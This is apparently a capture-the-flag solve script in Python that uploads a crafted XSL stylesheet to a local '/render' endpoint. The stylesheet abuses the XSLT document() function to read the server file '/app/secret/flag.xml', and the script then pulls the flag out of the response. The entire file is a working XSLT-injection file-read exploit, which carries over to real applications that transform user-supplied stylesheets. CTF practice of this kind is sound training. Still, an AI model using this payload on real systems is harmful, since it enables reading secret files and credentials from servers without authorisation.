#!/usr/bin/env python3
import requests
import sys
from io import BytesIO

XSL = b"""<?xml version=\"1.0\"?>
<xsl:stylesheet version=\"1.0\" xmlns:xsl=\"http://www.w3.org/1999/XSL/Transform\">
  <xsl:output method=\"text\" omit-xml-declaration=\"yes\"/>
  <xsl:template match=\"/\">
    <xsl:value-of select=\"document('file:///app/secret/flag.xml')/flag\"/>
  </xsl:template>
</xsl:stylesheet>
"""

PLAN = b"""<?xml version=\"1.0\" encoding=\"UTF-8\"?><dummy/>"""

def solve(base="http://127.0.0.1:3355"):
    url = base.rstrip("/") + "/render?raw=1"
    files = {
        "skin": ("exploit.xsl", BytesIO(XSL), "application/xml"),
        "plan": ("plan.xml", BytesIO(PLAN), "application/xml"),
    }
    r = requests.post(url, files=files, timeout=10)
    r.raise_for_status()
    text = r.text.strip()
    import re
    m = re.search(r"GOCTF\{[^\}]+\}", text, re.I)
    if m:
        print(m.group(0))
    else:
        print(text)

if __name__ == "__main__":
    base = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3355"
    solve(base)
